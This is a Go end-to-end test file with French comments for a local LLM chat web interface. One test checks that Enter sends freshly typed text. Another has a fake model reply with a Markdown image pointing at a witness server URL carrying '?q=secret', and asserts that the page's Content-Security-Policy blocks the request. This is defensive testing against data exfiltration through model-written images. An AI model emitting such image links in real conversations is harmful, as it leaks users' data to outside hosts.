package e2e

import (
	"context"
	"fmt"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/chromedp/chromedp"

	"github.com/Tough-Respawn/go-loom/internal/fakellm"
)

// openUI lance le binaire contre un distant factice et ouvre l'interface dans Chrome
// (test sauté sans Chrome).
func openUI(t *testing.T, fake *fakellm.Server) (context.Context, string) {
	t.Helper()
	root := t.TempDir()
	port := freePort(t)
	writeFile(t, filepath.Join(root, "config", "local.toml"), fmt.Sprintf("[chat]\nweb_port = %d\n", port))
	writeFile(t, filepath.Join(root, "models", "remote", "fake", "model.toml"),
		fmt.Sprintf("base_url = %q\nmodel = \"fake-model\"\n", fake.URL))
	base := start(t, buildBinary(t), root)

	actx, acancel := chromedp.NewExecAllocator(context.Background(), append(chromedp.DefaultExecAllocatorOptions[:], chromedp.DisableGPU)...)
	t.Cleanup(acancel)
	ctx, cancel := chromedp.NewContext(actx)
	t.Cleanup(cancel)
	ctx, stop := context.WithTimeout(ctx, 60*time.Second)
	t.Cleanup(stop)
	if err := chromedp.Do(ctx, chromedp.Navigate(base), chromedp.WaitVisible(chromedp.CSS("textarea"))); err != nil {
		if strings.Contains(err.Error(), "executable file not found") {
			t.Skip("pas de Chrome : ", err)
		}
		t.Fatal(err)
	}
	return ctx, base
}

// send tape msg dans le composeur et appuie sur Entrée dans la même image.
func send(t *testing.T, ctx context.Context, msg string) {
	t.Helper()
	js := `(() => { const ta = document.querySelector('textarea'); ta.value = ` + fmt.Sprintf("%q", msg) + `;
		ta.dispatchEvent(new Event('input', { bubbles: true }));
		ta.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
		return true; })()`
	if _, err := chromedp.Run(ctx, chromedp.Evaluate[bool](js)); err != nil {
		t.Fatal(err)
	}
}

// TestComposerEnterSendsFreshText : Entrée juste après la frappe (même image, avant le
// rendu différé par requestAnimationFrame) envoie le texte saisi, pas le brouillon du
// rendu précédent (UI-12).
func TestComposerEnterSendsFreshText(t *testing.T) {
	fake := fakellm.Start(fakellm.Reply{Text: []string{"ok"}}, fakellm.Reply{Text: []string{"ok"}}, fakellm.Reply{Text: []string{"ok"}})
	defer fake.Close()
	ctx, _ := openUI(t, fake)
	const msg = "bonjour depuis le clavier"
	send(t, ctx, msg)
	deadline := time.Now().Add(15 * time.Second)
	for time.Now().Before(deadline) {
		for _, r := range fake.Requests() {
			if strings.Contains(fmt.Sprint(r.Body["messages"]), msg) {
				return
			}
		}
		time.Sleep(100 * time.Millisecond)
	}
	t.Fatalf("Entrée n'a pas envoyé %q au modèle (%d requête(s) reçue(s))", msg, len(fake.Requests()))
}

// TestCSPBlocksExfiltrationImage (WEB-06) : la page porte la CSP de la spec, et une image
// Markdown hors de Loom écrite par le modèle, rendue dans le fil, n'émet aucune requête
// (serveur témoin muet). La meta CSP de index.html (UI-22) bloque aussi : sans elle ni
// l'en-tête, le témoin est contacté ; avec l'en-tête seul, il ne l'est plus.
func TestCSPBlocksExfiltrationImage(t *testing.T) {
	var hits atomic.Int32
	witness := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { hits.Add(1) }))
	defer witness.Close()
	img := witness.URL + "/x.png"
	fake := fakellm.Start(fakellm.Reply{Text: []string{"voici ![](" + img + "?q=secret)"}})
	defer fake.Close()
	ctx, base := openUI(t, fake)
	resp, err := http.Get(base)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if csp := resp.Header.Get("Content-Security-Policy"); !strings.Contains(csp, "img-src 'self' data: blob:;") {
		t.Fatalf("GET / sans CSP de page : %q", csp)
	}
	send(t, ctx, "montre l'image")
	if err := chromedp.Do(ctx, chromedp.WaitReady(chromedp.CSS(fmt.Sprintf(`img[src^=%q]`, img)))); err != nil {
		t.Fatalf("image jamais rendue dans le fil : %v", err)
	}
	time.Sleep(time.Second) // laisse au navigateur le temps d'émettre la requête s'il le devait
	if n := hits.Load(); n != 0 {
		t.Fatalf("le navigateur a contacté le serveur témoin %d fois (exfiltration)", n)
	}
}
